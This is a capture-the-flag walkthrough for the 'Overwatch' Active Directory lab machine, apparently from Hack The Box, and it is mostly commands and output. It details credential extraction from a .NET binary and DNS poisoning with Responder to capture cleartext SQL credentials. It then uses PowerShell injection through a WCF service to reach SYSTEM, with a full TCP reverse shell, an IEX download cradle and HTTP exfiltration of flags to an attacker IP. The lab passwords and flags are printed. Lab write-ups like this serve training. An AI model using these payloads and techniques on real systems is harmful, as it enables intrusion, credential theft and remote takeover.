# Overwatch HTB — Walkthrough
**Target:** 10.129.4.116
**Domain:** overwatch.htb
**DC Hostname:** S200401.overwatch.htb
**OS:** Windows Server 2022 (Build 20348)
**Difficulty:** (Active Directory)

---

## Flags
| Flag | Value |
|------|-------|
| User | `a5936f12ecb63725cdce9235bc1d2e49` |
| Root | `686b221921802fc2cd20f20911dc3e20` |

---

## Phase 1 — Reconnaissance

### Nmap Initial Scan
```bash
nmap -sSCV -A --min-rate 4000 -T4 10.129.4.116 --privileged -o nmap.txt
```

**Key open ports:**
| Port | Service | Notes |
|------|---------|-------|
| 53 | DNS | Domain Controller confirmed |
| 88 | Kerberos | DC confirmed |
| 135/593 | MSRPC | |
| 139/445 | SMB | Signing required |
| 389/3268 | LDAP / Global Catalog | |
| 464 | kpasswd5 | |
| 3389 | RDP | |
| 5985 | WinRM | Key target |
| **6520** | **MSSQL** | Non-standard port — Microsoft SQL Server 2022 RTM |
| 9389 | ADWS | Active Directory Web Services |

**Identified:**
- Domain: `overwatch.htb`
- NetBIOS Name: `OVERWATCH`
- Computer Name: `S200401`
- FQDN: `S200401.overwatch.htb`
- OS: Windows Server 2022 Build 20348
- SMB signing: **enabled and required** (blocks NTLM relay to SMB)

**Add to /etc/hosts:**
```
10.129.4.116  overwatch.htb S200401.overwatch.htb
```

### Full Port Scan
```bash
nmap -p- --min-rate 5000 10.129.4.116
```
Additional ports found: `6520` (MSSQL), `9389` (ADWS)

---

## Phase 2 — Enumeration

### SMB Anonymous / Null Session
```bash
netexec smb 10.129.4.116 -u '' -p '' --shares
smbclient -L //10.129.4.116
```

**Result:** Null auth accepted but share enumeration denied via netexec.
Smbclient with blank password revealed shares:

| Share | Permissions | Notes |
|-------|-------------|-------|
| ADMIN$ | — | Default |
| C$ | — | Default |
| IPC$ | — | Default |
| NETLOGON | — | DC logon scripts |
| **software$** | READ | **Custom non-standard share** |
| SYSVOL | — | Group policies |

### MSSQL on Port 6520
```bash
nmap -sCV -p 6520 10.129.4.116
```
Identified: **Microsoft SQL Server 2022 RTM** (version 16.00.1000.00), instance `SQLEXPRESS`.

### software$ Share Enumeration
```bash
smbclient //10.129.4.116/software$ -N -c "recurse ON; ls"
```

Found `\Monitoring\` directory containing a custom .NET monitoring application:

| File | Significance |
|------|-------------|
| `overwatch.exe` | Custom monitoring app binary (.NET 4.7.2) |
| `overwatch.exe.config` | WCF service configuration |
| `overwatch.pdb` | Debug symbols |
| EntityFramework.SqlServer.dll | App talks to SQL Server |
| System.Data.SQLite.dll | App also uses SQLite |
| System.Management.Automation.dll | App runs PowerShell |

### Downloading and Analysing the Config File
```bash
smbclient //10.129.4.116/software$ -N -c "get Monitoring\overwatch.exe.config overwatch.exe.config"
```

`overwatch.exe.config` revealed a **WCF service endpoint**:
```xml
<add baseAddress="http://overwatch.htb:8000/MonitorService" />
```
- Service: `MonitoringService`
- Binding: `basicHttpBinding` (SOAP over HTTP)
- MEX endpoint at `/mex` (WSDL exposed)
- Debug mode: ON (`includeExceptionDetailInFaults="True"`)
- Port 8000 not open externally → **localhost only, firewalled**

---

## Phase 3 — Credential Discovery

### Binary String Extraction
```bash
smbclient //10.129.4.116/software$ -N -c "get Monitoring\overwatch.exe overwatch.exe"
strings -el overwatch.exe
```

**Hardcoded SQL connection string found:**
```
Server=localhost;Database=SecurityLogs;User Id=sqlsvc;Password=TI0LKcfHzZw1Vv;
```

| Field | Value |
|-------|-------|
| **Username** | `sqlsvc` |
| **Password** | `TI0LKcfHzZw1Vv` |
| Database | SecurityLogs (actual DB: `overwatch`) |

Additional interesting strings:
- `Stop-Process -Name  -Force` — PowerShell process kill
- `Microsoft\Edge\User Data\Default\History` — reads Edge browser history
- `CheckEdgeHistory` — function that logs browser URLs to SQL every 30 seconds

---

## Phase 4 — Authenticated Enumeration

### Credential Validation
```bash
netexec smb 10.129.4.116 -u 'sqlsvc' -p 'TI0LKcfHzZw1Vv' --shares
netexec winrm 10.129.4.116 -u 'sqlsvc' -p 'TI0LKcfHzZw1Vv'
```
- SMB: **Valid** — READ on SYSVOL, NETLOGON, software$
- WinRM: **Denied** — sqlsvc has no group memberships

### MSSQL Access
```bash
netexec mssql 10.129.4.116 --port 6520 -u 'sqlsvc' -p 'TI0LKcfHzZw1Vv' -q "SELECT SYSTEM_USER; SELECT IS_SRVROLEMEMBER('sysadmin');"
```
- Login: `OVERWATCH\sqlsvc` (Windows auth)
- Sysadmin: **No**
- Only SA account is disabled

### Domain User Enumeration
```bash
netexec smb 10.129.4.116 -u 'sqlsvc' -p 'TI0LKcfHzZw1Vv' --users
```
Found **105 domain users** including:
- `sqlsvc` — service account (our current user)
- `sqlmgmt` — **SQL management service account**
- `Adam.Russell` — **member of Domain Admins**
- ~100 regular employees in `CN=employees` group

### LDAP Enumeration
```bash
ldapsearch -x -H ldap://10.129.4.116 -D "overwatch\sqlsvc" -w 'TI0LKcfHzZw1Vv' -b "DC=overwatch,DC=htb" "(sAMAccountName=sqlmgmt)" memberOf
```

Key findings:
- `sqlsvc` — **no group memberships** (explains WinRM denial)
- `sqlmgmt` — **member of Remote Management Users** → WinRM access if password found
- `Adam.Russell` — **Domain Admins**
- Lockout policy: **lockoutThreshold = 0** (no lockout!)

---

## Phase 5 — Binary Decompilation

### Install ilspycmd and Decompile
```bash
dotnet tool install ilspycmd --version 8.2.0.7535 -g
~/.dotnet/tools/ilspycmd overwatch.exe
```

**Full WCF service source code recovered. Key vulnerability:**

```csharp
public string KillProcess(string processName)
{
    // POWERSH​ELL INJECTION — no sanitization!
    string text = "Stop-Process -Name " + processName + " -Force";
    Runspace val = RunspaceFactory.CreateRunspace();
    val.Open();
    Pipeline val2 = val.CreatePipeline();
    val2.Commands.AddScript(text);
    val2.Commands.Add("Out-String");
    Collection<PSObject> collection = val2.Invoke();
    // returns output
}
```

**Attack payload:** `KillProcess("a; <PS_COMMAND> #")` executes arbitrary PowerShell.

**CheckEdgeHistory (runs every 30 seconds):**
```csharp
Timer timer = new Timer(30000.0);  // 30 second timer
timer.Elapsed += CheckEdgeHistory;
// Reads: %LOCALAPPDATA%\Microsoft\Edge\User Data\Default\History
// SQL injection via URL → INSERT INTO EventLog ... VALUES (... '" + url + "' ...)
```

**Constraint:** Port 8000 is firewalled — WCF service only accessible from localhost.

---

## Phase 6 — MSSQL Linked Server Attack

### Discovering SQL07 Linked Server
```bash
netexec mssql 10.129.4.116 --port 6520 -u 'sqlsvc' -p 'TI0LKcfHzZw1Vv' \
  -q "SELECT name, provider, data_source FROM sys.servers;"
```
Found: **Linked server `SQL07`** (data source: `SQL07`, no DNS record).

### DNS Poisoning via Responder's DNSUpdate
```bash
# Start Responder (MSSQL module listens on port 1433)
sudo responder -I tun0 -v

# Verify MSSQL module active
ss -tlnp | grep 1433  # LISTEN on *%tun0:1433

# Add DNS A record for SQL07 → our IP
python3 /usr/share/responder/tools/DNSUpdate.py \
  -DNS 10.129.4.116 \
  -u 'overwatch\sqlsvc' \
  -p 'TI0LKcfHzZw1Vv' \
  -a "ad" -r "SQL07" -d "10.10.15.62"

# Verify
nslookup SQL07.overwatch.htb 10.129.4.116
# SQL07.overwatch.htb → 10.10.15.62 ✓
```

### Triggering the MSSQL Linked Server Connection
```bash
netexec mssql 10.129.4.116 --port 6520 -u 'sqlsvc' -p 'TI0LKcfHzZw1Vv' \
  -q "EXEC ('SELECT @@SERVERNAME') AT SQL07;"
```
Result: `"TCP Provider: An existing connection was forcibly closed by the remote host."`
→ SQL Server connected to our Responder on port 1433!

### Cleartext Credentials Captured
```bash
cat /usr/share/responder/logs/MSSQL-Cleartext-ClearText-10.129.4.116.txt
```
```
sqlmgmt : bIhBbzMMnB82yx
```

The SQL07 linked server was configured with **SQL authentication** — credentials captured in **cleartext** by Responder's MSSQL module.

---

## Phase 7 — Initial Access (User Flag)

### WinRM Shell via Evil-WinRM
```bash
netexec winrm 10.129.4.116 -u 'sqlmgmt' -p 'bIhBbzMMnB82yx'
# [+] overwatch.htb\sqlmgmt:bIhBbzMMnB82yx (Pwn3d!)

evil-winrm -i 10.129.4.116 -u sqlmgmt -p 'bIhBbzMMnB82yx'
```

### User Flag
```
C:\Users\sqlmgmt\Desktop\user.txt
a5936f12ecb63725cdce9235bc1d2e49
```

---

## Phase 8 — Privilege Escalation (SYSTEM / Root Flag)

### The Vulnerability

Port 8000 is firewalled externally but bound to 0.0.0.0, making it reachable from localhost.
The decompiled `KillProcess` WCF method concatenates user input directly into a PowerShell pipeline with no sanitization:

```csharp
string text = "Stop-Process -Name " + processName + " -Force";
// → input "a; whoami #" becomes:
// → Stop-Process -Name a; whoami # -Force
```

Injection format: `a; <PAYLOAD> #`
The `a` provides a process name (Stop-Process fails non-terminally), `;` separates statements, `#` comments out the trailing ` -Force`.

### Delivery Method

Port 8000 is only accessible from localhost, so payloads must be sent from within the sqlmgmt WinRM session. To avoid PowerShell quoting issues when piping through netexec, all scripts were base64-encoded and executed via `powershell -EncodedCommand`.

**Wrapper script pattern (run on Kali, then base64-encode):**
```powershell
$wc = New-Object System.Net.WebClient
$wc.Headers.Add("Content-Type", "text/xml")
$wc.Headers.Add("SOAPAction", '"http://tempuri.org/IMonitoringService/KillProcess"')
$body = @'
<?xml version="1.0" encoding="utf-8"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
  <s:Body>
    <KillProcess xmlns="http://tempuri.org/">
      <processName>a; <PAYLOAD> #</processName>
    </KillProcess>
  </s:Body>
</s:Envelope>
'@
$wc.UploadString("http://localhost:8000/MonitorService", $body)
```

**Encode and send:**
```bash
cat script.ps1 | iconv -t utf-16le | base64 -w 0
netexec winrm 10.129.4.116 -u 'sqlmgmt' -p 'bIhBbzMMnB82yx' -X "powershell -EncodedCommand <BASE64>"
```

### Step 1 — Start HTTP Server on Kali

```bash
cd /tmp && python3 -m http.server 8080 > /tmp/http.log 2>&1 &
```

### Step 2 — Identify the Service Account

**Payload:** `a; $u=(whoami);iwr http://10.10.15.62:8080/?data=$u -UseBasicParsing #`

```bash
# HTTP log confirms:
# GET /?data=nt%20authority%5Csystem
```

**Result: overwatch.exe runs as NT AUTHORITY\SYSTEM**

### Step 3 — Reverse Shell (Confirmation)

**`/tmp/shell.ps1` (served via HTTP):**
```powershell
$client = New-Object System.Net.Sockets.TCPClient('10.10.15.62',4444)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i)
    $sendback = (iex $data 2>&1 | Out-String)
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
    $stream.Write($sendbyte,0,$sendbyte.Length)
    $stream.Flush()
}
$client.Close()
```

```bash
# Start listener
nc -lvnp 4444
```

**Payload:** `a; IEX(New-Object Net.WebClient).DownloadString('http://10.10.15.62:8080/shell.ps1') #`

Target fetches `shell.ps1` from HTTP server → reverse shell connects back as **NT AUTHORITY\SYSTEM** ✓

### Step 4 — Root Flag Exfiltration

**Payload:** `a; $f=(type C:\Users\Administrator\Desktop\root.txt);iwr http://10.10.15.62:8080/?flag=$f -UseBasicParsing #`

```bash
# HTTP log:
# GET /?flag=686b221921802fc2cd20f20911dc3e20
```

### Root Flag
```
C:\Users\Administrator\Desktop\root.txt
686b221921802fc2cd20f20911dc3e20
```

---

## Credentials Summary

| Account | Password | Access |
|---------|----------|--------|
| sqlsvc | TI0LKcfHzZw1Vv | SMB READ, MSSQL (non-sysadmin) |
| sqlmgmt | bIhBbzMMnB82yx | WinRM shell, user flag |
| NT AUTHORITY\SYSTEM | — | Via WCF injection, root flag |

---

## Full Attack Chain

```
[Anonymous SMB]
    └─ software$ share (READ, no auth)
        └─ overwatch.exe + overwatch.exe.config downloaded

[.NET Binary Analysis]
    ├─ strings -el → hardcoded SQL connection string
    │       sqlsvc : TI0LKcfHzZw1Vv
    └─ ilspycmd decompilation → WCF KillProcess PowerShell injection (port 8000, localhost-only)

[Authenticated Enumeration as sqlsvc]
    ├─ LDAP → sqlmgmt is member of Remote Management Users (WinRM target)
    ├─ LDAP → Adam.Russell is Domain Admin
    ├─ MSSQL (port 6520) → linked server SQL07 discovered (no DNS record)
    └─ Lockout policy: lockoutThreshold = 0 (safe to spray)

[MSSQL Linked Server Abuse]
    ├─ Responder started → MSSQL module listening on port 1433
    ├─ DNSUpdate.py → SQL07.overwatch.htb → 10.10.15.62 (our IP)
    ├─ EXEC ('SELECT @@SERVERNAME') AT SQL07 → DC connects to Responder
    └─ Responder MSSQL module → cleartext credentials captured
            sqlmgmt : bIhBbzMMnB82yx

[Initial Access — User Flag]
    └─ evil-winrm → sqlmgmt WinRM shell
        └─ C:\Users\sqlmgmt\Desktop\user.txt → a5936f12ecb63725cdce9235bc1d2e49

[Privilege Escalation — Root Flag]
    ├─ SOAP request to http://localhost:8000/MonitorService (from sqlmgmt session)
    ├─ KillProcess("a; <payload> #") → unsanitized PowerShell injection
    ├─ overwatch.exe runs as NT AUTHORITY\SYSTEM (confirmed via HTTP callback)
    ├─ IEX download-cradle → SYSTEM reverse shell
    └─ C:\Users\Administrator\Desktop\root.txt → 686b221921802fc2cd20f20911dc3e20
```

---

## Key Techniques Used

| Technique | Tool / Method | Phase |
|-----------|--------------|-------|
| SMB anonymous enumeration | smbclient | 2 |
| .NET Unicode string extraction | strings -el | 3 |
| .NET binary decompilation | ilspycmd 8.2.0.7535 | 5 |
| LDAP authenticated enumeration | ldapsearch / netexec | 4 |
| BloodHound AD enumeration | bloodhound-python | 4 |
| MSSQL linked server discovery | netexec mssql sys.servers | 6 |
| DNS record injection | Responder DNSUpdate.py | 6 |
| MSSQL cleartext credential capture | Responder MSSQL module | 6 |
| WinRM lateral movement | evil-winrm | 7 |
| WCF SOAP PowerShell injection | System.Net.WebClient + base64 | 8 |
| HTTP exfiltration / download cradle | Python HTTP server + iwr/IEX | 8 |
| PowerShell reverse shell | TCP socket shell | 8 |
